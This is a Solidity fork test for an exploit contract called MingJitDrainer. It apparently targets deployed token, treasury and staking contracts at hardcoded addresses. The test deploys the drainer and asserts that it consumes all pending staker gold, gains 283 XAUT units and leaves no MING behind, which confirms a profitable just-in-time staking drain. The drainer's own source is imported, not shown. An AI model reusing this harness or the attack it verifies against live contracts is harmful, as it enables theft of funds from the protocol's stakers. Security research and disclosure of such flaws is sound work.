// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "./../src/MingJitDrainer.s.sol";

contract MingJitDrainerForkTest {
    VmM internal constant vm = VmM(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant MING  = 0x35771285a60B2aA5d4f5AcB917cc019Ee1DF7777;
    address internal constant XAUT  = 0x21cAef8A43163Eea865baeE23b9C2E327696A3bf;
    address internal constant TREASURY = 0x427992090a24122Df5b77b5cC259804af7Ad8844;
    address internal constant STAKING = 0x9515533189751237D92A77068a61D1D100ABd966;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    receive() external payable {}

    function testAtomicJitFork() public {
        vm.deal(address(this), 1 ether);
        uint256 startBnb = address(this).balance;
        uint256 startXaut = IERC20M(XAUT).balanceOf(address(this));
        uint256 goldBefore = ITreasuryM(TREASURY).stakerGoldHeld();
        uint256 stakedBefore = IStakingM(STAKING).totalStaked();

        MingJitDrainer drainer = new MingJitDrainer{value: 0.003 ether}();
        require(address(drainer) != address(0), "deploy failed");

        uint256 xautGain = IERC20M(XAUT).balanceOf(address(this)) - startXaut;
        int256 bnbDelta = int256(address(this).balance) - int256(startBnb);
        emit log_named_uint("goldBefore", goldBefore);
        emit log_named_uint("stakedBefore", stakedBefore);
        emit log_named_uint("xautGainUnits", xautGain);
        emit log_named_int("bnbDeltaWei", bnbDelta);
        require(goldBefore == 344, "unexpected pending gold");
        require(ITreasuryM(TREASURY).stakerGoldHeld() == 0, "gold not consumed");
        require(xautGain == 283, "unexpected xaut gain");
        require(bnbDelta == -472144216789542, "unexpected bnb delta");
        require(IERC20M(MING).balanceOf(address(this)) == 0, "leftover MING");
    }
}
